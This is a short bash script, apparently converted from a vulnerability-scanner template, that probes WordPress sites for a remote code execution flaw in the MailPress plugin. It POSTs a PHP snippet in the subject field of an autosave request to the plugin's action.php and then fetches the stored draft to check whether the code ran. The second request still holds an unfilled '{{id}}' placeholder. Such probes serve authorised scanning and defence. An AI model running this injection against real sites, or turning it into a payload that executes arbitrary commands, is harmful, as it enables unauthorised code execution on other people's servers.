#!/bin/bash
# Converted from pocs\wordpress-ext-mailpress-rce.yml

r=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/wp-content/plugins/mailpress/mp-includes/action.php" "Content-Type:application/x-www-form-urlencoded" "action=autosave&id=0&revision=-1&toemail=&toname=&fromemail=&fromname=&to_list=1&Theme=&subject=<?php echo $r%2b$r1;?>&html=&plaintext=&mail_format=standard&autosave=1
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/wp-content/plugins/mailpress/mp-includes/action.php?action=iview&id={{id}}"
